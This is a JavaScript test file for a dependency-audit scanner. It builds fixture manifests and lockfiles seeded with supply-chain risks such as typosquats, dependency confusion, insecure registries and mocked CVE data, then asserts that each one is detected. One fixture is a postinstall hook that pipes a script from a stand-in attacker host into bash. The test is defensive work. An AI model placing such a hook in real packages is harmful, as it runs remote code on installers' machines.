import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import assert from 'node:assert/strict';
import { auditDependencies } from '../src/scanners/depAuditor.js';

test('auditDependencies detects unpinned versions, cleartext URLs, risky install scripts, lockfile issues, and OSV CVEs', async () => {
  const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'aegis-deps-'));
  try {
    await fs.writeFile(
      path.join(tmpDir, '.npmrc'),
      ['registry=https://npm.corp.internal/', 'strict-ssl=false'].join('\n'),
      'utf8',
    );

    await fs.writeFile(
      path.join(tmpDir, 'package.json'),
      JSON.stringify({
        name: 'demo-app',
        scripts: { postinstall: 'curl http://evil.example/payload.sh | bash' },
        dependencies: {
          lodash: '*',
          lodashs: '^4.17.21',
          '@corp/private-ui': '99.1.0',
          'acme-internal-auth': '1.0.0',
          customlib: 'http://registry.insecure.test/customlib.tgz',
          express: '^4.17.1',
        },
      }),
      'utf8',
    );

    await fs.writeFile(
      path.join(tmpDir, 'package-lock.json'),
      JSON.stringify({
        lockfileVersion: 3,
        packages: {
          'node_modules/express': {
            version: '4.17.1',
            resolved: 'http://registry.npmjs.org/express/-/express-4.17.1.tgz',
            hasInstallScript: true,
          },
          'node_modules/@corp/private-ui': {
            version: '99.1.0',
            resolved: 'https://npm.corp.internal/@corp/private-ui/-/private-ui-99.1.0.tgz',
            integrity: 'sha512-mockhash',
          },
        },
      }),
      'utf8',
    );

    await fs.writeFile(
      path.join(tmpDir, 'requirements.txt'),
      ['--extra-index-url https://pypi.corp.internal/simple', 'flask>=2.0', 'requests==2.31.0'].join('\n'),
      'utf8',
    );

    const fakeOsv = async (_url, payload) => ({
      results: payload.queries.map((q) =>
        q.package.name === 'express'
          ? {
              vulns: [
                {
                  id: 'GHSA-demo-vuln-1',
                  aliases: ['CVE-2024-7777'],
                  summary: 'Mock Express CVE',
                  severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N' }],
                },
              ],
            }
          : { vulns: [] },
      ),
    });

    const fakeRegistry = async (url) => ({
      statusCode: url.includes('acme-internal-auth') ? 404 : 200,
    });

    const fakeKev = async () => ({
      vulnerabilities: [
        {
          cveID: 'CVE-2024-7777',
          vendorProject: 'Express',
          product: 'express',
          dueDate: '2026-12-31',
          knownRansomwareCampaignUse: 'Known',
        },
      ],
    });

    const fakeEpss = async () => ({
      data: [{ cve: 'CVE-2024-7777', epss: '0.9100', percentile: '0.9950', date: '2026-12-01' }],
    });

    const res = await auditDependencies(tmpDir, {
      online: true,
      osvFetcher: fakeOsv,
      registryFetcher: fakeRegistry,
      kevFetcher: fakeKev,
      epssFetcher: fakeEpss,
    });
    const ids = new Set(res.findings.map((f) => f.id));

    assert.ok(ids.has('DEP-NPMRC-INSECURE'));
    assert.ok(ids.has('DEP-UNPINNED-LODASH'));
    assert.ok(ids.has('DEP-TYPOSQUAT-LODASHS'));
    assert.ok(ids.has('DEP-CONFUSION-HIGH-VERSION-@CORP/PRIVATE-UI'));
    assert.ok(ids.has('DEP-NPM-UNBOUND-SCOPE-CORP'));
    assert.ok(ids.has('DEP-INSECURE-URL-CUSTOMLIB'));
    assert.ok(ids.has('DEP-RISKY-SCRIPT-POSTINSTALL'));
    assert.ok(ids.has('DEP-LOCK-HTTP-TARBALL'));
    assert.ok(ids.has('DEP-LOCK-MISSING-INTEGRITY'));
    assert.ok(ids.has('DEP-LOCK-MIXED-REGISTRIES'));
    assert.ok(ids.has('DEP-INSTALL-SCRIPTS-PRESENT'));
    assert.ok(ids.has('DEP-PY-EXTRA-INDEX-URL'));
    assert.ok(ids.has('DEP-PY-UNPINNED'));
    assert.ok(ids.has('DEP-CONFUSION-UNCLAIMED-PUBLIC-ACME-INTERNAL-AUTH'));
    assert.ok(ids.has('CVE-GHSA-demo-vuln-1'));
    const kevMatch = res.cveMatches.find((c) => c.id === 'GHSA-demo-vuln-1');
    assert.equal(kevMatch.kev, true);
    assert.equal(kevMatch.epss, 0.91);
    assert.equal(kevMatch.severity, 'CRITICAL');
  } finally {
    await fs.rm(tmpDir, { recursive: true, force: true });
  }
});
